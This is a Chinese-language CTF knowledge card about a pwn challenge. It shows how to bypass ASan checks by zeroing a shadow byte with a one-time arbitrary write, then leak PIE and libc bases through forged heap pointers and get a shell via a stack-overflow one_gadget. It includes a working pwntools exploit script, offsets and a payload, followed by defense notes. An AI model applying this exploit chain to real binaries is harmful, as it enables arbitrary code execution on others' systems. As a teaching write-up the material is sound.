---
id: ctf-pwn-asan-shadow-byte-zero-write-bypass-uaf-overflow-onegadget
title: ASan 静态编译堆题的 checker 绕过：单次任意地址写 0 清零 ASan shadow 字节令 UAF/堆溢出检查失效，伪造指针泄露基址后栈溢出 ret one_gadget（追加 0x100 个 0x00 清栈满足约束）
type: scenario
domain: ctf
path: ctf/pwn
technique: asan-shadow-byte-zero-write-bypass-heap-onegadget
tags:
- pwn
- heap
- asan
- shadow-memory
- uaf
- heap-overflow
- cfi
- one-gadget
- libc-2.27
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1342
  verified_at: '2026-12-17T03:16:15+08:00'
  notes: 已对照原文全文与 12 张图核对：main/add_note/show_note/update_note/delete_note/secret 反编译、shadow 映射 (addr>>3)+0x7fff8000、secret 一次性任意地址写 0（v2>>44 时 |0x700000000000）、update_note 的 strlen+1 读入与 +8 cfi_check 比较不匹配走 __ubsan_handle_cfi_check_fail_abort、delete_note 不清 notes 指针、图 07 ASan heap-use-after-free 与 shadow 图例、图 08/09 堆布局、图 12 /bin/dash 均与卡片一致；exp 常量（0x114AB0、0xE4FA0、0x4f322、471、0x100 个 0x00、0xc047fff8008-4）与原文一致；已把 PoC 中进程文件名改为通用 ./chall 以去除原题名；dedup 为 related/new（均为 glibc 堆题，非同链）；未在本机复跑
url: /docs/ctf/pwn/ctf-pwn-asan-shadow-byte-zero-write-bypass-uaf-overflow-onegadget/
draft: false
kb_aliases:
- ASan shadow 绕过
- shadow byte 清零
- ASan 检查绕过
- 自定义 allocator 堆题
- one_gadget 清栈
- static ASan pwn
---

## 一句话结论

目标程序静态编译了 AddressSanitizer（`_asan_report_load8/_asan_report_store8`，shadow 地址 `(addr>>3)+0x7fff8000`）与 UBSan CFI 检查，并用 ASan 自带分配器取代 glibc malloc：`delete_note` 不清空 notes 指针的 UAF、`update_note` 按 `strlen(content)+1` 读入的堆溢出都会被 shadow 检查拦住；题目 `secret` 功能提供**一次性任意地址写 0**，把目标地址的 ASan shadow 字节清零即可让该区域被视作 addressable、绕过 checker，随后伪造 note 指针泄露 PIE/libc 基址，最后覆盖栈上返回地址为 libc one_gadget（`0x4f322`），并在 payload 末尾追加 `0x100` 个 `\x00` 清栈使 one_gadget 约束成立，返回后拉起 shell。

## 原理

- **ASan 检查机制**：插桩后的每次 8 字节读写调用 `_asan_report_load8/store8(addr)`；ASan 维护 1/8 比例的 shadow 内存，`shadow(addr) = (addr >> 3) + 0x7fff8000`，shadow 字节 0 表示该 8 字节可访问，`fa`（heap-left-redzone）、`fd`（freed-heap-region）等表示不可访问（原文报错截图打印的 shadow 图例即这些值）。逆向后可算出任意地址对应的 shadow 字节。
- **被检查拦住的漏洞**：
  - `delete_note()`：`free(content)`、`free(note_struct)` 后不清空 `notes[idx]` 指针 → 悬空指针 UAF，但再次访问会触发 `heap-use-after-free` 的 `_asan_report_*` 并 abort。
  - `update_note()`：`v3 = strlen(*v9) + 1; read_until_nl_or_max(*v9, v3)` —— 读入上限是「当前内容 strlen + 1」而不是分配大小，读完后在新长度处再写入 8 字节 ID（`*v5 = v4`）；只要绕过检查并操纵长度/指针，即形成堆溢出。
  - `secret()`（菜单 666）：`v2 = read_ul(); if(v2 >> 44) v0 = v2 | 0x700000000000; else v0 = v2; *v0 = 0; secret_enable = 0;` —— 仅一次的任意地址写 0。
- **绕过 checker**：把这份 0 写到 ASan shadow 内存上 —— `secret(shadow_addr)` 将目标 granule 的 shadow 字节清 0，后续对已释放/越界区域的读写不再触发 `_asan_report_*`。原文报错截图明确能看到「写入 00 可以绕过 checker」。
- **堆布局与 CFI 校验**：程序用自建（ASan）分配器，`notes[10]` 槽指向 16 字节结构 `{ char *content; void *cfi_check; }`；`update_note` 会取结构 +8 的 `cfi_check` 与全局 `cfi_check` 比较，不等则走 `__ubsan_handle_cfi_check_fail_abort` → `__sanitizer::Die()` abort，所以不能随意伪造函数指针域。
- **泄露**：绕过检查后，用 UAF/溢出把某条 note 的 content 指针改成目标地址，`show_note()` 以 `%s` 打印该地址内容 → 先泄露堆/程序指针得到 PIE 基址（`pbase = leak - 0x114AB0`），再指向 GOT/函数指针泄露 libc（`base = leak - 0xE4FA0`）。
- **getshell 路径**：作者先试 glibc `malloc_hook` 路线（ASan allocator 下无效，且改到被 CFI 校验的指针会触发 `__ubsan_handle_cfi_check_fail_abort`）；跟进 abort 路径可见 `call rax`，其 rax 来自 BSS 中可写变量；直接写 one_gadget 约束不满足，最终改为覆盖栈上返回地址：`payload = 'a'*471 + p64(libc + 0x4f322) + '\x00'*0x100`，末尾 0x100 个 0 字节清空栈上残留，使 libc-2.27 one_gadget 的栈约束成立，返回后 `execve("/bin/sh")`（截图显示 `/bin/dash` 被拉起）。
- **为什么成立**：ASan/UBSan 是插桩检查而非硬件保护，shadow 内存可写且检查只读 shadow 字节，一次能到达 shadow 的任意写即可关闭检查；而程序自带的 CFI 仅保护特定调用点，无法阻止栈上 ret 被覆写。

## 触发条件

- 目标 ELF 静态编译了 ASan/UBSan 运行时（存在 `_asan_report_load8/_asan_report_store8`、`__ubsan_handle_cfi_check_fail_abort` 符号），shadow 映射 `(addr>>3)+0x7fff8000` 成立且 shadow 区可写。
- 存在任意写/零写原语能写到 shadow 内存（本题为一次性的 `secret()` 任意地址写 0）。
- 存在被 ASan 拦住的 UAF 或长度可控堆溢出（本题 delete 不清指针 + update 用 strlen+1 读入），并可通过伪造指针做 info leak 得到 PIE/libc 基址。
- 目标 libc 有约束可满足的 one_gadget；CFI 校验的调用点不能直接篡改时，需找未受保护的 `call rax` 或回到栈 ret 覆写。

## 利用步骤

1. 逆向确认 ASan 机制与 shadow 计算 `shadow = (addr >> 3) + 0x7fff8000`；确认 `secret`（666）一次性任意地址写 0、`update_note` 的 cfi_check 校验和 `strlen+1` 读入、`delete_note` 后 notes 指针不清空。
2. 计算待越界/重用地址的 shadow 字节并调用 `secret(shadow)` 清零（原文 exp：`secret(0xc047fff8008-4)`），让随后的 UAF/溢出访问通过 `_asan_report_*` 检查。
3. 用 update/溢出改动 note 结构、伪造 content 指针 → `show(0)` 作读原语：先泄露堆/PIE 指针得 `pbase = leak - 0x114AB0`；再把指针指到含 libc 指针的位置泄露 libc（`base = leak - 0xE4FA0`）。
4. 取 libc-2.27 one_gadget（示例 `0x4f322`）；注意改 `malloc_hook` 类被 CFI 校验的指针会触发 `__ubsan_handle_cfi_check_fail_abort` → `__sanitizer::Die()`。
5. 走栈覆写：把返回地址覆盖为 `libc_base + 0x4f322`，payload 末尾追加 `0x100` 个 `\x00` 清空栈上残留以满足 one_gadget 约束（原文 `payload = 'a'*471 + p64(base+0x4f322) + '\x00'*0x100`）。
6. 触发返回后 one_gadget 执行 `execve("/bin/sh")`，原文截图显示 `/bin/dash` 被拉起。

## PoC

```python
from pwn import *
p = process('./chall', env={'LD_PRELOAD': './libc-2.27.so'})  # 本地；远程用 remote
# 交互函数 add/show/update/delete/secret 略（见原文 exp）

add(0x10, 'a'*8, 0x123456789abcdef)
for i in range(4):
    add(0x10, 'b'*8, 123)

secret(0xc047fff8008 - 4)          # 清零 ASan shadow 字节，绕过 checker

update(0, '\x02'*0x12, 0x111111111)
update(0, '\x02'*0x10 + p64(0x02ffffff00000002)[:7], 0x01f000ff1002ff)
delete(0)
add(0x10, p64(0x602000000018), 0)  # 伪造 content 指针
show(0)
addr = u64(get('\n')[:-1] + '\x00\x00')
pbase = addr - 0x114AB0            # 程序基址

update(5, p64(pbase+0x347DF0)[:2], (pbase+0x347DF0) >> 8)
show(0)
addr = u64(get('\n')[:-1] + '\x00\x00')
base = addr - 0xE4FA0              # libc 基址

update(5, p64(pbase+0x0FB08A0), p64(pbase+0x7AE140))
# ... 原文随后交互触发 update(0, payload)：
payload = 'a'*471 + p64(base + 0x4f322) + '\x00'*0x100   # 0x100 个 0 清栈满足 one_gadget 约束
p.interactive()
```

说明：片段摘自原文 exp（libc-2.27、one_gadget `0x4f322`）；原文截图显示执行后 `/bin/dash` 启动。未在本机复跑。

## 变体与关联

- **ASan shadow 篡改泛化**：任意写（不只写 0）可把 shadow 设为任意值；写 0 可把 freed/redzone granule 标成 addressable；`(addr>>3)+0x7fff8000` 是 x86_64 ASan 默认映射，其它平台/配置需按目标调整。
- **one_gadget 约束满足**：在栈溢出 payload 末尾追加大量 0 字节（如 0x100 个 `\x00`）清空栈上残留，可满足 one_gadget 的 `[rsp+..]==NULL` 类约束，也可换更易满足的 one_gadget。
- **CFI/UBSan 校验绕过**：程序自实现的 `cfi_check` 比较失败走 `__ubsan_handle_cfi_check_fail_abort` → `__sanitizer::Die()`；绕过方式是找未受 CFI 保护的间接调用点（本题 BSS 中可控的 `call rax`）或改栈 ret。
- **关联**：[[binary-pwn-heap-house-of-orange-single-free-fastbin-malloc-hook-onegadget]]（常规 glibc 堆 one_gadget 路线，在 ASan allocator 下不适用）、[[binary-pwn-heap-cpp-animal-edit-size-mismatch-environ-onegadget]]、[[ctf-pwn-array-index-oob-byte-arb-rw-stack-rop-onegadget]]、[[binary-pwn-heap-protobuf-ez-buf-memcpy-overread-tcache-safelink-got-onegadget]]。
- **边界**：没有能到达 shadow 的任意写、shadow 不可写、ASLR 无泄露、无满足约束的 one_gadget 时需换路线；glibc tcache/fastbin 攻击在 ASan allocator 下失效（隔离/quarantine 与 redzone 让不同块不相邻）。

## 检测与防御

- 本题为题型记录。现实启示：ASan/UBSan 是调试检测工具而非安全缓解，静态编入二进制时其 shadow 内存与 abort 路径本身可被利用，不应把 checker 当防护。
- 分析侧：二进制出现 `_asan_report_*` / `__ubsan_handle_cfi_check_fail_abort` 符号时按「有检查器」建模，关注任意写能否覆盖 shadow 区（`0x7fff8000+` 偏移处）和 BSS 中的可写函数指针；日志中 `__sanitizer::Die` 前是否有异常 shadow 写入。
- 编译/防御：生产环境不要静态链接 sanitizer 运行时；需要内存安全时使用硬件级保护（CFI、PAC、MTE 等）与真实边界检查，而非可写的 shadow 元数据。
